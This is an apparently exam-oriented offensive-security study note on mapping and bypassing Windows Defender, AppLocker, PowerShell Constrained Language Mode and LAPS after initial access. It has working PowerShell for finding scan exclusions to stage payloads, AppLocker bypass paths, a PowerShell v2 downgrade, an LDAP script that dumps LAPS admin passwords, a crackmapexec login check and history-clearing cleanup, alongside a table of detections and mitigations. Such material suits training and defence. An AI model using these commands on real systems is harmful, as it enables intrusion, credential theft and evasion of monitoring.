# Enumerating Security Controls — Active Directory Defensive Posture Assessment
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have gained initial access to a Windows host and need to map the defensive landscape before executing noisy enumeration, dropping tools, or attempting privilege escalation.
>
> **FLOW:** CHECK DEFENDER → ENUM APPLOCKER → ASSESS CLM → HUNT LAPS → ADAPT TACTICS
>
> **PRIMARY CHECKS:** `Get-MpComputerStatus` → `Get-AppLockerPolicy` → `$ExecutionContext.SessionState.LanguageMode` → LAPS Delegation
>
> **GOAL:** Identify active security controls (AV, Whitelisting, CLM, LAPS) to select appropriate evasion techniques, avoid triggering alerts, and find misconfigurations that allow for bypasses or lateral movement.

---

## 🎯 OBJECTIVE

Systematically profile the host's defensive posture immediately upon initial access. By understanding the specific implementations of Windows Defender, AppLocker, PowerShell Constrained Language Mode (CLM), and LAPS, operators can dynamically adapt their tooling—pivoting from standard PowerShell frameworks to Living Off the Land (LOL), obfuscation, or memory-only execution to maintain stealth and operational continuity.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Rapid One-Liner Security Assessment
Write-Host "Defender: $((Get-MpComputerStatus).RealTimeProtectionEnabled) | Language: $($ExecutionContext.SessionState.LanguageMode) | AppLocker: $(if(Get-AppLockerPolicy -Effective -ErrorAction SilentlyContinue){'Enabled'}else{'Disabled'})"
```

## Manual

### Core Control Checks
```powershell
# 1. Windows Defender Status & Exclusions
Get-MpComputerStatus | Select-Object RealTimeProtectionEnabled, BehaviorMonitorEnabled, OnAccessProtectionEnabled
Get-MpPreference | Select-Object -ExpandProperty ExclusionPath, ExclusionProcess

# 2. AppLocker Effective Policy
Get-AppLockerPolicy -Effective | Select-Object -ExpandProperty RuleCollections

# 3. PowerShell Language Mode
$ExecutionContext.SessionState.LanguageMode

# 4. LAPS Deployment Check (Registry)
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\GPExtensions\{D76B9641-3288-4f75-942D-087DE603E3EA}" -ErrorAction SilentlyContinue
```

> [!CHECK]  
> **Key Indicators of High-Security Environments:**
> - **Defender:** `RealTimeProtectionEnabled: True` and `BehaviorMonitorEnabled: True`.
> - **AppLocker:** Explicit `Deny` rules for `powershell.exe`, `cmd.exe`, or script extensions.
> - **CLM:** `$ExecutionContext.SessionState.LanguageMode` returns `ConstrainedLanguage` or `RestrictedLanguage`.
> - **LAPS:** Presence of the LAPS GUID in the registry or readable `ms-Mcs-AdmPwd` attributes in AD.

---

# 🧭 02 — DECISION TREE

```text
                     INITIAL HOST ACCESS GAINED
                          │
                          ▼
                 Check Windows Defender Status
                 (Real-Time / Behavior Monitor)
                    │           │
                 ACTIVE       INACTIVE
                    │           │
                    ▼           ▼
              Require AV       Standard Tools
              Evasion/LOL      Execution OK
                    │
                    ▼
                 Check AppLocker Policies
                 (Get-AppLockerPolicy -Effective)
                    │           │
                 ENFORCED     NOT ENFORCED
                    │           │
                    ▼           ▼
              Hunt Bypasses    Execute Scripts
              (SysWOW64, ISE,  Directly
               Writable Dirs)
                    │
                    ▼
                 Check PowerShell Language Mode
                 ($ExecutionContext...)
                    │           │
             CONSTRAINED     FULL LANGUAGE
                    │           │
                    ▼           ▼
              Downgrade to     Execute PowerView/
              PS v2.0 or use   C2 Frameworks
              .NET/COM limits
                    │
                    ▼
                 Enumerate LAPS & Security Gaps
                 (Find Delegated Groups / Exclusions)
                    │
                    ▼
                 Adapt Tooling & Execute Enumeration
```

---

# 💥 03 — EXPLOITATION & BYPASS TECHNIQUES

## Attack Vector 1 — Windows Defender Evasion

> [!WHEN]  
> Defender is active, and dropping standard tools (e.g., PowerView, Mimikatz) results in immediate quarantine or alert generation.

### EXPLOIT — Identify Exclusions
```powershell
# Find directories or processes excluded from scanning
Get-MpPreference | Select-Object -ExpandProperty ExclusionPath
Get-MpPreference | Select-Object -ExpandProperty ExclusionProcess

# If C:\Temp or sqlservr.exe is excluded, stage payloads there.
```

### EXPLOIT — Bypass Strategies
- **Obfuscation:** Use tools like Invoke-Obfuscation or Chimera to mangle PowerShell scripts.
- **Memory-Only Execution:** Use `Invoke-Expression` (IEX) with `Net.WebClient` to avoid writing to disk.
- **AMSI Bypass:** Patch `amsi.dll` in memory before executing malicious scripts.

---

## Attack Vector 2 — AppLocker Enumeration & Bypass

> [!WHEN]  
> AppLocker is enforcing rules that block `powershell.exe` or restrict execution to specific directories.

### CHECK
```powershell
# View effective rules and identify Deny/Allow conditions
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

# Check registry for granular rules
Get-ChildItem "HKLM:SOFTWARE\Policies\Microsoft\Windows\SrpV2" -Recurse
```

### EXPLOIT — Common Bypass Locations
If `%SYSTEM32%\WINDOWSPOWERSHELL\V1.0\POWERSHELL.EXE` is blocked, attempt:
```cmd
# 1. 32-bit PowerShell
%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe

# 2. PowerShell ISE
%SystemRoot%\system32\WindowsPowerShell\v1.0\PowerShell_ISE.exe
%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\PowerShell_ISE.exe

# 3. PowerShell Core
pwsh.exe
```

### EXPLOIT — Writable Directory Abuse
AppLocker often allows execution from "trusted" directories. If a standard user can write to these, AppLocker is bypassed:
```text
C:\Windows\System32\spool\drivers\color\
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys\
C:\Windows\System32\Tasks_Migrated\
C:\Windows\SysWOW64\Tasks\Microsoft\Windows\PLA\System\
C:\Windows\Tasks\
```

---

## Attack Vector 3 — PowerShell Constrained Language Mode (CLM)

> [!WHEN]  
> PowerShell is restricted via AppLocker or WDAC, forcing the session into `ConstrainedLanguage` mode, which blocks COM objects, `Add-Type`, and arbitrary .NET reflection.

### CHECK
```powershell
# Verify current mode
$ExecutionContext.SessionState.LanguageMode

# Test specific restrictions
try { New-Object -ComObject "WbemScripting.SWbemLocator"; Write-Host "[+] COM OK" } catch { Write-Host "[-] COM Blocked" }
try { Add-Type -TypeDefinition "public class Test { }"; Write-Host "[+] Add-Type OK" } catch { Write-Host "[-] Add-Type Blocked" }
```

### EXPLOIT — Bypass Strategies
1. **PowerShell Downgrade:** Force version 2.0, which lacks CLM and Script Block Logging.
   ```cmd
   powershell.exe -version 2
   ```
2. **LOLBins:** Use `cmd.exe`, `wscript.exe`, `cscript.exe`, or `mshta.exe` to execute payloads outside of the PowerShell host.
3. **Unmanaged Code:** Execute compiled C# binaries (`.exe`) rather than raw `.ps1` scripts, as AppLocker/CLM primarily targets scripts unless strict hash/publisher rules are applied to executables.

---

## Attack Vector 4 — LAPS (Local Administrator Password Solution)

> [!WHEN]  
> You need to identify lateral movement paths via local administrator accounts, but passwords are randomized by LAPS.

### CHECK — LAPSToolkit
```powershell
Import-Module .\LAPSToolkit.ps1

# Find groups delegated to read LAPS passwords
Find-LAPSDelegatedGroups

# Find users with extended rights (Read ms-Mcs-AdmPwd)
Find-AdmPwdExtendedRights
```

### EXPLOIT — Manual LDAP Extraction (No Toolkit)
```powershell
# Query AD directly for the LAPS password attribute
$Searcher = New-Object System.DirectoryServices.DirectorySearcher
$Searcher.Filter = "(&(objectCategory=computer)(ms-MCS-AdmPwd=*))"
$Searcher.PropertiesToLoad.Add("ms-MCS-AdmPwd") | Out-Null
$Searcher.PropertiesToLoad.Add("cn") | Out-Null

$Results = $Searcher.FindAll()
foreach ($Computer in $Results) {
    Write-Host "Computer: $($Computer.Properties["cn"][0]) | Password: $($Computer.Properties["ms-MCS-AdmPwd"][0])"
}
```

### EXPLOIT — Target LAPS Readers
If you cannot read LAPS passwords directly, identify the groups that *can* (e.g., `LAPS Admins`, `HelpDesk`), and target those users for Kerberoasting, Phishing, or ACL abuse.

---

# 🧪 04 — VERIFICATION

After identifying a bypass or extracting credentials:

```powershell
# 1. Verify AppLocker/CLM bypass by executing a benign .NET call
[System.Security.Principal.WindowsIdentity]::GetCurrent().Name

# 2. Verify LAPS credential validity
# Use CrackMapExec or PsExec to test the extracted local admin hash/password
crackmapexec smb 172.16.5.25 -u Administrator -p '<LAPS_PASSWORD>' --local-auth
```

> [!SUCCESS]  
> Expected: Successful execution of restricted commands without triggering Defender alerts, or successful SMB authentication using the extracted LAPS password.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Security control enumeration generates Event ID 4104 (Script Block Logging) and 4688 (Process Creation). Minimize your footprint.

### Cleanup Procedures
```powershell
# 1. Clear PowerShell command history
Remove-Item $env:APPDATA\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt -ErrorAction SilentlyContinue
Clear-History

# 2. Remove any testing artifacts dropped in writable AppLocker bypass directories
Remove-Item "C:\Windows\Tasks\test.exe" -Force -ErrorAction SilentlyContinue

# 3. Revert any temporary environment changes
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SECURITY CONTROLS ASSESSMENT WORKFLOW
│
├── 1. DEFENDER
│    ├── Check Real-Time/Behavior Monitor
│    └── Hunt Exclusions (Get-MpPreference)
│
├── 2. APPLOCKER
│    ├── Dump Rules (Get-AppLockerPolicy)
│    └── Test Bypasses (SysWOW64, ISE, Writable Dirs)
│
├── 3. CLM
│    ├── Check $ExecutionContext.SessionState.LanguageMode
│    └── Downgrade to PS v2.0 or pivot to CMD/LOLBins
│
├── 4. LAPS
│    ├── Check Registry GUID
│    └── Extract ms-Mcs-AdmPwd via LDAP or LAPSToolkit
│
└── 5. ADAPT
     └── Select tools based on the weakest link identified
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Defender Status** | `Get-MpComputerStatus \| Select RealTimeProtectionEnabled, BehaviorMonitorEnabled` |
| **Defender Exclusions** | `Get-MpPreference \| Select -ExpandProperty ExclusionPath` |
| **AppLocker Policy** | `Get-AppLockerPolicy -Effective \| select -ExpandProperty RuleCollections` |
| **AppLocker Registry** | `Get-ChildItem "HKLM:SOFTWARE\Policies\Microsoft\Windows\SrpV2" -Recurse` |
| **Check CLM** | `$ExecutionContext.SessionState.LanguageMode` |
| **Test COM in CLM** | `try { New-Object -ComObject "WbemScripting.SWbemLocator" } catch { "Blocked" }` |
| **PS Downgrade** | `powershell.exe -version 2` |
| **LAPS Registry Check** | `Get-ItemProperty "HKLM:\...\GPExtensions\{D76B9641-3288-4f75-942D-087DE603E3EA}"` |
| **LAPS Delegated Groups** | `Find-LAPSDelegatedGroups` (Requires LAPSToolkit) |
| **Manual LAPS Query** | `$Searcher.Filter = "(&(objectCategory=computer)(ms-MCS-AdmPwd=*))"` |
| **Firewall Status** | `Get-NetFirewallProfile \| Select Name, Enabled` |
| **Sysmon Check** | `Get-Service \| Where {$_.Name -match "Sysmon"}` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **Security Enumeration** | High volume of `Get-MpComputerStatus`, `Get-AppLockerPolicy`, or LDAP queries for `ms-Mcs-AdmPwd`. | Monitor for anomalous reconnaissance commands via EDR. Restrict LAPS read rights strictly via ACLs. |
| **AppLocker Bypass** | Execution of `powershell_ise.exe`, `SysWOW64\powershell.exe`, or binaries in `C:\Windows\Tasks`. | Implement strict AppLocker rules covering all PowerShell variants. Remove write permissions for standard users in "trusted" directories. |
| **PS Downgrade (v2.0)** | Event ID 4103/4104 showing `powershell.exe -version 2` or Engine state changes. | **Uninstall PowerShell v2.0** via Windows Features. It is deprecated and lacks modern security logging. |
| **CLM Bypass (LOLBins)** | `cmd.exe`, `wscript.exe`, or `mshta.exe` spawning suspicious child processes or making network connections. | Use WDAC (Windows Defender Application Control) to restrict LOLBins. Monitor process trees heavily. |
| **LAPS Password Theft** | Event ID 4662 (Directory Service Access) reading the `ms-Mcs-AdmPwd` property from non-admin accounts. | Audit AD read access to LAPS attributes. Ensure only highly privileged, monitored accounts can read LAPS. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the security tool is active."**
> 
> The vulnerability is **the inconsistent application of security controls, the presence of legacy fallback mechanisms (like PS v2.0 or 32-bit binaries), and the over-delegation of read rights (like LAPS readers), which allow attackers to map the defensive perimeter and slip through the cracks.**

> [!TLDR]  
> **1. Check Defender (Status/Exclusions) → 2. Enumerate AppLocker (Rules/Bypasses) → 3. Assess CLM (Downgrade/LOL) → 4. Hunt LAPS (Delegation/Passwords) → 5. Adapt tooling to the weakest control.**

> [!WARNING]  
> **Never execute noisy C2 frameworks or standard enumeration scripts blindly.** A single execution of PowerView in a `FullLanguage` environment with active Defender and AppLocker will result in immediate detection and session death. Always map the environment using native, low-and-slow commands first, and tailor your payload delivery to bypass the specific controls identified.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

